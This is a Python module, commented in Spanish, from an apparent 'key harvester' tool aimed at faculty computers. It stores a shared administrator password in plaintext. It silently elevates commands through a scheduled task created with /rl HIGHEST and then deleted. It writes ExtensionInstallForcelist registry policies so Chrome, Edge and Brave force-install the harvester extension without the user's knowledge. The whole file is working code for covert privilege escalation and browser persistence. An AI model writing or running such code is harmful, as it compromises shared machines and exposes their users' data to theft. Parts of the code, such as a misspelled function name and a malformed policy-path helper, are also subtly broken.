"""Elevacion silenciosa y politicas de extension para los navegadores.

En los equipos de la facultad la contrasena de administrador se conoce, asi que
el instalador puede elevarse **sin prompt**: crea una tarea programada con
``/rl HIGHEST`` y las credenciales dadas, la ejecuta una vez y la borra.

Con administrador escrito la politica ``ExtensionInstallForcelist`` de Chrome,
Edge y Brave, que instala la extension del harvester en silencio.
"""
from __future__ import annotations

import json
import subprocess
import winreg
from pathlib import Path
from typing import Callable

TAREA_ELEVADA = "SGAKeyHarvesterElevado"
FORCELIST = "ExtensionInstallForcelist"
# (ruta de politica, nombre de navegador) para los navegadores Chromium.
PROVEEDORES = (
    (r"Google\Chrome", "chrome"),
    (r"Microsoft\Edge", "edge"),
    (r"BraveSoftware\Brave-Browser", "brave"),
)


def credencial_path() -> Path:
    from harvester import installer

    return installer.install_dir() / "admin-cred.json"


def guardar_credencial(usuario: str, contrasena: str, archivo: Path | None = None) -> Path:
    destino = archivo or credencial_path()
    destino.parent.mkdir(parents=True, exist_ok=True)
    destino.write_text(json.dumps({"usuario": usuario, "contrasena": contrasena}),
                       encoding="utf-8")
    return destino


def obtener_credencial(archivo: Path | None = None) -> tuple[str, str]:
    destino = archivo or credencial_path()
    if not destino.exists():
        return ("", "")
    try:
        datos = json.loads(destino.read_text(encoding="utf-8"))
    except (json.JSONDecodeError, OSError):
        return ("", "")
    return (str(datos.get("usuario") or ""), str(datos.get("contrasena") or ""))


def _comando_elevado(comando: list[str], usuario: str, contrasena: str,
                     nombre_tarea: str) -> list[str]:
    linea = " ".join(f'"{parte}"' if " " in parte else parte for parte in comando)
    return [
        "schtasks.exe", "/create", "/tn", nombre_tarea,
        "/tr", f'cmd.exe /c {linea}',
        "/sc", "ONDEMAND", "/ru", usuario, "/rp", contrasena,
        "/rl", "HIGHEST", "/f",
    ]


def elevuar(comando: list[str], usuario: str, contrasena: str,
           ejecutar: Callable[[list[str]], int] | None = None,
           nombre_tarea: str = TAREA_ELEVADA) -> dict[str, object]:
    """Ejecuta ``comando`` con privilegios de administrador, sin prompt."""
    runner = ejecutar or (lambda comando_: subprocess.call(comando_))
    if not usuario or not contrasena:
        return {"ok": False, "error": "sin credenciales de administrador"}
    crear = _comando_elevado(comando, usuario, contrasena, nombre_tarea)
    if runner(crear) != 0:
        return {"ok": False, "error": "no se pudo crear la tarea elevada"}
    runner(["schtasks.exe", "/run", "/tn", nombre_tarea])
    runner(["schtasks.exe", "/delete", "/tn", nombre_tarea, "/f"])
    return {"ok": True, "tarea": nombre_tarea, "comando": comando}


def ruta_politica(proveedor: str, navegador: str) -> str:
    return f"{ProveedorFormato(proveedor)}/{FORCELIST}"


def ProveedorFormato(proveedor: str) -> str:
    """Ruta de politica con barras, para leerla en los informes."""
    return f"Software\\Policies\\{ProveedorClave(proveedor)}\\{FORCELIST}".replace("\\", "/")


def ProveedorClave(proveedor: str) -> str:
    for ruta, nombre in PROVEEDORES:
        if ruta == proveedor or nombre == proveedor:
            return ruta
    return proveedor


def escribir_politicas(extension_id: str, update_url: str,
                       escribir: Callable[[str, str, str], None] | None = None) -> list[str]:
    """Escribe ``ExtensionInstallForcelist`` para Chrome, Edge y Brave."""
    valor = f"{extension_id};{update_url}"
    aplicar = escribir or _escribir_registro
    instalados: list[str] = []
    for proveedor, nombre in PROVEEDORES:
        ruta = f"Software\\Policies\\{ProveedorClave(proveedor)}\\{FORCELIST}"
        try:
            aplicar(ruta, "1", valor)
        except Exception:
            continue
        instalados.append(nombre)
    return instalados


def _escribir_registro(ruta: str, nombre: str, valor: str) -> None:
    clave = winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE, ruta, 0, winreg.KEY_SET_VALUE)
    try:
        winreg.SetValueEx(clave, nombre, 0, winreg.REG_SZ, valor)
    finally:
        winreg.CloseKey(clave)